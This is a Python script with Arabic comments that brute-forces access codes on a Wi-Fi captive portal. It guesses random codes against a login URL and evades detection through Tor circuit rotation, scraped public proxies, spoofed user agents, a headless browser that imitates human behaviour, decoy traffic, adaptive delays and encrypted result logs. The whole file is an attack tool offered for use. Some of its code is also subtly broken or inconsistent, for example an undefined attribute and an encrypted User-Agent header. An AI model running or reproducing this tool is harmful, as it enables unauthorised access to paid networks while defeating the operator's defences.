import os
import sys
import time
import random
import json
import requests
from stem import Signal
from stem.control import Controller
from cryptography.fernet import Fernet
from fake_useragent import UserAgent
from selenium import webdriver
from selenium.webdriver.common.action_chains import ActionChains
from pyvirtualdisplay import Display
from bs4 import BeautifulSoup

# تهيئة المتغيرات العالمية
CONFIG = {
    "target_url": "http://your-wifi-portal.com/login",
    "char_set": "0123456789ABCDEF",
    "code_length": 12,
    "fixed_part": "WIFI-",
    "max_attempts": 1000,
    "min_delay": 3.0,
    "max_delay": 15.0,
    "proxy_strategy": "tor",  # tor, public, or mixed
    "success_indicators": ["welcome", "success", "تم الدخول"],
    "stop_on_success": True,
    "max_depth": 3  # عمق طبقات Tor
}

class AdvancedProxySystem:
    def __init__(self):
        self.proxy_sources = [
            'https://api.proxyscrape.com/v2/?request=getproxies&protocol=http',
            'https://raw.githubusercontent.com/TheSpeedX/SOCKS-List/master/http.txt',
            'https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list.txt'
        ]
        self.proxies = []
        self.tor_ports = [9050 + i for i in range(CONFIG['max_depth'])]
        self.current_tor_layer = 0
        self.refresh_proxies()
        
    def refresh_proxies(self):
        """جلب قائمة وكلاء جديدة من مصادر متعددة"""
        self.proxies = []
        for source in self.proxy_sources:
            try:
                response = requests.get(source, timeout=30)
                self.proxies += [p.strip() for p in response.text.split('\n') if p.strip()]
            except Exception as e:
                print(f"فشل جلب الوكلاء من {source}: {str(e)}")
        self.proxies = list(set(self.proxies))
        print(f"تم تحميل {len(self.proxies)} وكيل")
        
    def get_random_proxy(self):
        """الحصول على وكيل عشوائي من القائمة"""
        if not self.proxies:
            self.refresh_proxies()
        return random.choice(self.proxies)
    
    def rotate_tor(self):
        """تغيير عنوان IP لشبكة Tor مع طبقات متعددة"""
        self.current_tor_layer = (self.current_tor_layer + 1) % CONFIG['max_depth']
        port = self.tor_ports[self.current_tor_layer]
        
        with Controller.from_port(port=port + 1000) as controller:
            controller.authenticate()
            controller.signal(Signal.NEWNYM)
            print(f"تم تغيير عنوان IP لـ Tor (الطبقة {self.current_tor_layer + 1})")
        
        return port
    
    def get_proxy_config(self):
        """الحصول على إعدادات الوكيل بناءً على الاستراتيجية"""
        strategy = CONFIG['proxy_strategy']
        
        if strategy == 'tor':
            port = self.rotate_tor()
            return {
                'http': f'socks5://localhost:{port}',
                'https': f'socks5://localhost:{port}'
            }
            
        elif strategy == 'public':
            proxy = self.get_random_proxy()
            return {
                'http': f'http://{proxy}',
                'https': f'https://{proxy}'
            }
            
        else:  # استراتيجية مختلطة
            if random.random() > 0.7:
                port = self.rotate_tor()
                return {
                    'http': f'socks5://localhost:{port}',
                    'https': f'socks5://localhost:{port}'
                }
            else:
                proxy = self.get_random_proxy()
                return {
                    'http': f'http://{proxy}',
                    'https': f'https://{proxy}'
                }

class TrafficObfuscator:
    def __init__(self):
        self.key = Fernet.generate_key()
        self.cipher = Fernet(self.key)
        
    def encrypt_data(self, data):
        """تشفير البيانات باستخدام AES-GCM"""
        if isinstance(data, dict):
            data = json.dumps(data)
        return self.cipher.encrypt(data.encode()).decode()
        
    def decrypt_data(self, encrypted_data):
        """فك تشفير البيانات"""
        return self.cipher.decrypt(encrypted_data.encode()).decode()
        
    def add_decoy_traffic(self):
        """إضافة حركة مرور خداعية لمحاكاة السلوك الطبيعي"""
        decoy_sites = [
            'https://www.google.com/search?q=weather',
            'https://www.youtube.com/watch?v=dQw4w9WgXcQ',
            'https://www.facebook.com'
        ]
        
        for site in random.sample(decoy_sites, 2):
            try:
                requests.get(site, timeout=5)
                print(f"تم إرسال حركة مرور خداعية إلى: {site}")
            except:
                pass

class BrowserSimulator:
    def __init__(self, proxy_config=None):
        self.display = Display(visible=0, size=(1920, 1080))
        self.display.start()
        
        self.options = webdriver.FirefoxOptions()
        self.options.headless = True
        
        self.profile = webdriver.FirefoxProfile()
        self.ua = UserAgent()
        self.profile.set_preference("general.useragent.override", self.ua.random)
        
        if proxy_config:
            proxy_type = 'socks5' if 'socks5' in proxy_config['http'] else 'http'
            proxy_parts = proxy_config['http'].split('://')[1].split(':')
            
            self.profile.set_preference("network.proxy.type", 1)
            self.profile.set_preference("network.proxy.socks", proxy_parts[0])
            self.profile.set_preference("network.proxy.socks_port", int(proxy_parts[1]))
            self.profile.set_preference("network.proxy.socks_version", 5)
            self.profile.set_preference("network.proxy.socks_remote_dns", True)
            self.profile.update_preferences()
        
        self.driver = webdriver.Firefox(options=self.options, firefox_profile=self.profile)
    
    def human_like_behavior(self, url):
        """محاكاة سلوك بشري في التصفح"""
        self.driver.get(url)
        
        # التمرير العشوائي
        scroll_amount = random.randint(300, 1000)
        self.driver.execute_script(f"window.scrollBy(0, {scroll_amount})")
        
        # حركات الماوس
        actions = ActionChains(self.driver)
        elements = self.driver.find_elements_by_xpath("//*")
        for _ in range(random.randint(3, 7)):
            element = random.choice(elements)
            actions.move_to_element(element).pause(random.uniform(0.5, 2.0)).perform()
        
        # التفاعل مع العناصر
        inputs = self.driver.find_elements_by_tag_name('input')
        if inputs:
            for input_field in random.sample(inputs, min(2, len(inputs))):
                input_field.send_keys(''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=random.randint(5, 10))))
                time.sleep(random.uniform(0.2, 1.0))
        
        # الانتظار العشوائي
        time.sleep(random.uniform(CONFIG['min_delay'], CONFIG['max_delay']))
        
        return self.driver.page_source
    
    def close(self):
        """إغلاق المتصفح وإيقاف العرض الافتراضي"""
        self.driver.quit()
        self.display.stop()

class CardGuesser:
    def __init__(self):
        self.proxy_system = AdvancedProxySystem()
        self.obfuscator = TrafficObfuscator()
        self.results = []
        self.session_stats = {
            "attempts": 0,
            "successes": 0,
            "start_time": time.time()
        }
    
    def generate_code(self):
        """توليد كود تخمين عشوائي"""
        fixed = CONFIG.get('fixed_part', '')
        length = CONFIG['code_length']
        chars = CONFIG['char_set']
        return fixed + ''.join(random.choices(chars, k=length - len(fixed)))
    
    def check_success(self, content):
        """التحقق من النجاح بناءً على المؤشرات"""
        soup = BeautifulSoup(content, 'html.parser')
        text = soup.get_text().lower()
        
        for indicator in CONFIG['success_indicators']:
            if indicator in text:
                return True
        return False
    
    def test_code(self, code):
        """اختبار الكود باستخدام طبقات الحماية"""
        proxy_config = self.proxy_system.get_proxy_config()
        
        try:
            # المحاولة باستخدام الطلبات الخفيفة أولاً
            response = requests.get(
                CONFIG['target_url'],
                params={"username": code},
                proxies=proxy_config,
                timeout=15,
                headers={
                    "User-Agent": self.obfuscator.encrypt_data(self.ua.random),
                    "Accept-Language": "ar,en-US;q=0.9,en;q=0.8",
                    "X-Decoy-Traffic": "1"
                }
            )
            
            if self.check_success(response.text):
                return True
        except:
            pass
        
        # إذا فشلت الطريقة الخفيفة، استخدم محاكاة المتصفح
        try:
            simulator = BrowserSimulator(proxy_config)
            content = simulator.human_like_behavior(f"{CONFIG['target_url']}?username={code}")
            simulator.close()
            
            if self.check_success(content):
                return True
        except Exception as e:
            print(f"خطأ في محاكاة المتصفح: {str(e)}")
        
        return False
    
    def save_results(self, result):
        """حفظ النتائج بشكل مشفر"""
        encrypted = self.obfuscator.encrypt_data(result)
        with open('results.enc', 'a') as f:
            f.write(encrypted + '\n')
    
    def adaptive_delay(self):
        """تأخير تكيفي بناءً على معدل النجاح"""
        base_delay = random.uniform(CONFIG['min_delay'], CONFIG['max_delay'])
        
        if self.session_stats['attempts'] > 10:
            success_rate = self.session_stats['successes'] / self.session_stats['attempts']
            if success_rate < 0.05:
                return base_delay * 0.7  # زيادة السرعة
            elif success_rate > 0.2:
                return base_delay * 1.5  # تقليل السرعة لتجنب الاكتشاف
        
        return base_delay
    
    def run(self):
        """تشغيل النظام الرئيسي"""
        print("بدء عملية التخمين مع الحماية المتقدمة...")
        
        while self.session_stats['attempts'] < CONFIG['max_attempts']:
            code = self.generate_code()
            self.session_stats['attempts'] += 1
            
            start_time = time.time()
            success = self.test_code(code)
            elapsed = time.time() - start_time
            
            result = {
                "code": code,
                "success": success,
                "time": elapsed,
                "timestamp": time.strftime("%Y-%m-%d %H:%M:%S")
            }
            
            if success:
                self.session_stats['successes'] += 1
                print(f"✅ تم العثور على كود صالح: {code}")
                if CONFIG['stop_on_success']:
                    break
            
            self.save_results(result)
            self.obfuscator.add_decoy_traffic()
            
            delay = self.adaptive_delay()
            print(f"المحاولة #{self.session_stats['attempts']}: الكود {code} - النتيجة {'نجاح' if success else 'فشل'} - التأخير التالي: {delay:.2f} ثانية")
            time.sleep(delay)
        
        print(f"اكتملت العملية! النجاحات: {self.session_stats['successes']}/{self.session_stats['attempts']}")

if __name__ == "__main__":
    guesser = CardGuesser()
    guesser.run()